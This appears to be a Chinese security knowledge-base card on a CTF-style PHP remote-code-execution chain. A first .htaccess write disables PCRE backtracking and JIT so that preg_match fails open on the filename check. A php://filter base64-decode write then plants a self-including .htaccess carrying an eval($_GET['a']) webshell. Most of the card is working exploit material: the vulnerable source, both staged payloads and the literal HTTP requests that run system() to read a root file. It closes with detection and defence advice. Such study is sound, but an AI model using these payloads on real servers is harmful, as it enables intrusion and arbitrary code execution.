---
id: web-php-rce-filename-regex-pcre-bypass-phpfilter-base64-htaccess-autoappend-rce
title: 文件写接口文件名正则+内容关键字双过滤：.htaccess 关闭 PCRE 回溯绕过 preg_match，再用 php://filter/write=base64-decode 写 auto_append 自包含 .htaccess 执行 PHP
type: scenario
domain: web
path: web/php/rce
technique: filename-regex-pcre-backtrack-bypass-phpfilter-write-htaccess-autoappend-rce
tags:
- php
- apache
- htaccess
- pcre
- preg-match
- php-filter
- base64
- file-write
- file-inclusion
- rce
- filter-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T01:44:44+08:00'
  notes: 已对照原文核对：题目源码（内容 stristr 黑名单、filename preg_match == 1、file_put_contents 追加 'Just one chance'）、两阶段 .htaccess payload（pcre.backtrack_limit 0 + pcre.jit 0；php://filter/write=convert.base64-decode；auto_append_file .htaccess；#aa 反斜杠注释尾随垃圾）与原文字面量一致；原文环境 PHP7 需 pcre.jit 0。dedup 复核 top 相关卡（web-php-rce-htaccess-pcre-backtrack-limit-bypass、web-php-file-inclusion-htaccess-self-include-dirty-bypass 等）为同原语/同技巧但不同触发点，非同链。
url: /docs/web/php/rce/web-php-rce-filename-regex-pcre-bypass-phpfilter-base64-htaccess-autoappend-rce/
draft: false
kb_aliases:
- pcre.backtrack_limit 0
- pcre.jit 0
- preg_match 返回 false 绕过文件名过滤
- php://filter/write=convert.base64-decode
- file_put_contents 写 .htaccess
- auto_append_file 自包含
- '#aa 反斜杠注释尾随垃圾'
- 文件名白名单 a-z 点
---

## 一句话结论

当 `file_put_contents($filename, $content . "\n固定后缀")` 同时用 `preg_match("/[^a-z\.]/", $filename) == 1` 限制文件名只能是 a-z 和点、用关键字黑名单过滤内容、并在写入后追加脏文本时：第一步直接写 `.htaccess`（文件名合法）设置 `php_value pcre.backtrack_limit 0` 与 `php_value pcre.jit 0`（并以 `#aa\` 吸收追加脏文本），使下一次请求里 `preg_match` 因回溯超限返回 `false`（`false == 1` 为假）而放行任意 `$filename`；第二步用 `filename=php://filter/write=convert.base64-decode/resource=.htaccess` 加 base64 编码内容绕过内容黑名单，覆盖写入含 `auto_append_file ".htaccess"` 的自包含 `#aa<?php eval($_GET['a']);?>` 的 `.htaccess`，再次请求时脚本结束时自动包含 `.htaccess` 执行 `eval`，获得任意代码执行。

## 原理

- **双过滤的边界**：文件名正则 `[^a-z\.]` 只放行小写字母与点，所以 `.htaccess` 可写，但 `php://filter/...`（含 `/`、`:`、`=`）被拦；内容 `stristr` 黑名单（on/html/type/flag/upload/file 等）拦掉明文 `auto_append_file` 等配置文本。
- **preg_match 的三种返回值**：匹配 1、不匹配 0、出错（含超过 `pcre.backtrack_limit`）为 `false`。代码写的是 `preg_match(...) == 1`，`false == 1` 为假，于是 `Hacker` 分支不进入，任意文件名放行。`pcre.backtrack_limit`、`pcre.jit` 是 `PHP_INI_ALL`，mod_php 下可在 `.htaccess` 用 `php_value` 修改。把 `backtrack_limit` 设为 0 后，任何需要回溯的正则匹配直接报错返回 `false`。
- **PHP 7 必须同时 `pcre.jit 0`**：PHP 7 起 PCRE 默认启用 JIT（`pcre.jit=1`），JIT 路径下 `backtrack_limit=0` 并不使 `preg_match` 返回 `false`（原文环境仅在加了 `pcre.jit 0` 后才成功）。PHP 5 环境只需 `pcre.backtrack_limit 0`。
- **为什么先写 `.htaccess` 能生效**：Apache 在每个请求开始时读取 `.htaccess` 并应用 `php_value`，所以第一阶段写下的 PCRE 配置在下一次请求即起作用。即使脚本每次开头 `unlink` 掉除 `index.php` 外的文件，请求级配置已经加载，不受影响。
- **追加脏文本的容错**：写入的是 `$content . "\nJust one chance"`。第一阶段 payload 结尾写 `#aa\`：`#` 在 Apache 配置里开始注释，行尾 `\` 让下一行并入注释行，于是追加的 "Just one chance" 被注释掉，`.htaccess` 不会因非法指令 500。
- **php://filter 写链绕过内容黑名单**：`php://filter/write=convert.base64-decode/resource=.htaccess` 作为 filename（preg 已被绕过）时，`file_put_contents` 写入的数据先经过 `convert.base64-decode` 过滤器再落盘。把 `.htaccess` 原文 base64 编码作为 `$content` 即可避开 `stristr` 关键字检查，落盘自动还原为配置文本；base64 过滤器忽略非法字符，追加的 "Just one chance" 只会解码成行尾注释后的垃圾字节，不影响 `#` 开头的注释行。
- **第二阶段 `.htaccess` 的机关**：`php_value auto_append_file ".htaccess"` 让每个 PHP 请求在脚本结束后自动包含 `.htaccess`；其中 `#aa<?php eval($_GET['a']);?>` 一行对 Apache 是注释，对 PHP 是普通输出 `#aa` 加 `<?php ... ?>` 代码，于是每次请求都执行 `eval($_GET['a'])`。
- **为什么同一请求要打两次**：第一次请求时 Apache 加载的还是只有 PCRE 配置的旧 `.htaccess`（没有 auto_append），本次只完成“写入第二版 .htaccess”；下一次请求 Apache 才加载 `auto_append_file`。该请求中脚本开头 `unlink` 会删掉 `.htaccess`，但脚本随后又用同一 payload 重新把它写回来，脚本结束时 `auto_append_file ".htaccess"` 把刚写回的 `.htaccess` 包含进来执行 `eval`。因此同一条请求重放一次即可命中。

## 触发条件

- 存在可控 `$filename` + `$content` 的 `file_put_contents` 写文件点，写入目录可被 Web 访问，且 Apache + mod_php、`AllowOverride` 允许 `php_value` 与 `FileInfo`；
- 文件名过滤是正则白名单且用 `== 1` 或 `if (preg_match(...))` 之类布尔判断，没有显式处理 `false`（fail-open）；
- 内容过滤为关键字黑名单；写入后应用在末尾追加固定文本；
- 同目录有可请求的 PHP 脚本以触发 `.htaccess` 与 `auto_append_file`。

## 利用步骤

1. 审源码确认 `file_put_contents` 的 filename/content 过滤、追加后缀与服务器是 mod_php + `.htaccess` 可生效。
2. 第一阶段：以 `filename=.htaccess`（仅小写字母与点，合法）发送内容为 `php_value pcre.backtrack_limit 0`、`php_value pcre.jit 0` 的请求，结尾用 `#aa\` 吸收追加的脏文本。
3. 第二阶段：用 `filename=php://filter/write=convert.base64-decode/resource=.htaccess`，`content` 放第二阶段 `.htaccess`（含 `auto_append_file ".htaccess"` 与 `#aa<?php eval($_GET['a']);?>`）的 base64 文本（不出现 `file`/`on`/`type`/`flag`/`upload`/`html` 等关键字）。
4. 把同一请求再发一次（带 `a=system('cat ../../../root/flag.txt');exit;`），触发 `auto_append_file` 包含 `.htaccess` 执行 `eval`，拿到命令输出。
5. 若 `php_value` 不生效（PHP-FPM/Nginx），改用 `.user.ini` + `auto_prepend_file` 路线；若内容黑名单不同，调整 base64 文本或换 `convert.iconv` 过滤器。

## PoC

漏洞代码关键片段（原文题目）：

```php
$content = $_GET['content'];
if(stristr($content,'on') || stristr($content,'html') || stristr($content,'type') || stristr($content,'flag') || stristr($content,'upload') || stristr($content,'file')) { die(); }
$filename = $_GET['filename'];
if(preg_match("/[^a-z\.]/", $filename) == 1) { die(); }
file_put_contents($filename, $content . "\nJust one chance");
```

第一步：直接写第一阶段 `.htaccess`（`\n\r` 按原文 payload 的 `%0a%0d`）：

```text
php_value pcre.backtrack_limit 0
php_value pcre.jit 0

#aa\
```

实际请求（原文，URL 编码）：

```http
GET /?content=php_value%20pcre.backtrack_limit%200%0a%0dphp_value%20pcre.jit%200%0a%0d%0a%0d%23aa\&filename=.htaccess HTTP/1.1
```

第二步（同一请求打两次）：`content` 为下列 `.htaccess` 原文的 base64，`filename=php://filter/write=convert.base64-decode/resource=.htaccess`：

```text
php_value pcre.backtrack_limit    0
php_value auto_append_file    ".htaccess"
php_value pcre.jit   0

#aa<?php eval($_GET['a']);?>\
```

```http
GET /index.php?a=system('cat%20../../../root/flag.txt');exit;&content=<上述内容的base64，原文为 cGhwX3ZhbHVl...Pz5c<<>&filename=php://filter/write=convert.base64-decode/resource=.htaccess HTTP/1.1
```

（原文 base64 内容以 `<<` 结尾；base64 过滤器忽略非法字符。第一次该请求重写 `.htaccess`，第二次请求时 `auto_append_file` 生效并由脚本重写后的 `.htaccess` 执行 `eval($_GET['a'])`。）

## 变体与关联

- [[web-php-rce-htaccess-pcre-backtrack-limit-bypass]]：同一 PCRE 配置绕过原语（`.htaccess` 设 `pcre.backtrack_limit 0` + `pcre.jit 0` 让 `preg_match` 返回 false），但那篇绕过的是业务参数上的 `!preg_match` 校验；本卡把该原语用于“解锁文件名白名单”，进而用 `php://filter` 写链完成整条 RCE。
- [[web-php-file-inclusion-htaccess-self-include-dirty-bypass]]：`auto_append_file .htaccess` 自包含 + `#` 注释行执行 PHP + 尾随垃圾容忍（同源技巧）。
- [[web-php-file-inclusion-htaccess-auto-prepend-base64-filter]]、[[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]：base64 + `php://filter/convert.base64-decode` 的包含/预包含用法。
- 变体：`pcre.recursion_limit` 同样可调；`pcre.jit 0` 在 PHP 5 不需要；也可先写 `.user.ini` 若 PHP-FPM；内容过滤黑名单不同时可用 `convert.iconv.*` 过滤链代替 base64；`filename` 的 `php://filter` 修饰符可换 `resource=php://temp` 等（本场景用 `write=` 写链）。
- 边界：`AllowOverride None`/PHP-FPM 下 `.htaccess` 不生效；若代码用 `=== 1` 判断或对 `preg_match` 的 `false` 直接拒绝，则 PCRE 绕过不成立；若目录不可写 `.htaccess` 或 `auto_append_file` 被 `php_admin_value` 固定为空，则此链不成立。

## 检测与防御

- **代码层**：`preg_match` 安全判断必须 `=== 1`/`!== 1` 显式比较，把 `false` 当错误并以 fail-closed 拒绝；不要用字符集黑名单/白名单正则作唯一边界，文件名用规范化路径 + 白名单扩展名。
- **内容层**：不要只做关键词黑名单；对写出的内容做结构性校验；对 `php://`/`data://` 等流包装器前缀做黑名单与 `realpath` 校验，确保写入路径在本目录普通文件内。
- **Web 配置**：`AllowOverride None`，禁止上传/写入 `.htaccess`/`.user.ini`；`php_admin_value` 固定 `auto_prepend_file`/`auto_append_file` 为空；禁止用户级 `php_value pcre.*` 覆盖。
- **检测**：监控 `.htaccess` 出现 `pcre.backtrack_limit`、`pcre.jit`、`auto_append_file`、`php_value`、`#aa\`、`php://filter` 等特征；监控 `file_put_contents` 参数含 `php://`；监控请求中 `preg_match` 相关配置被修改后的异常写文件行为。
